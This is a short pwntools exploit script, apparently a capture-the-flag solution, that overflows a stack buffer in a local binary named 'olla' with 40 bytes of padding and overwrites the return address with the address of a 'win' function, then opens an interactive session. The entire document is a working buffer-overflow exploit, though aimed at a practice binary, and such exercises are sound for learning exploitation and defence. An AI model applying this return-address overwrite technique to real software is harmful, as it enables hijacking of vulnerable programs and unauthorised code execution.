from pwn import *

elf = ELF('./olla')
p = process('./olla')

offset = 40
win_addr = elf.symbols['win']   # otomatis bener, gak perlu hardcode

payload = b'A' * offset + p64(win_addr)

p.sendline(payload)
p.interactive()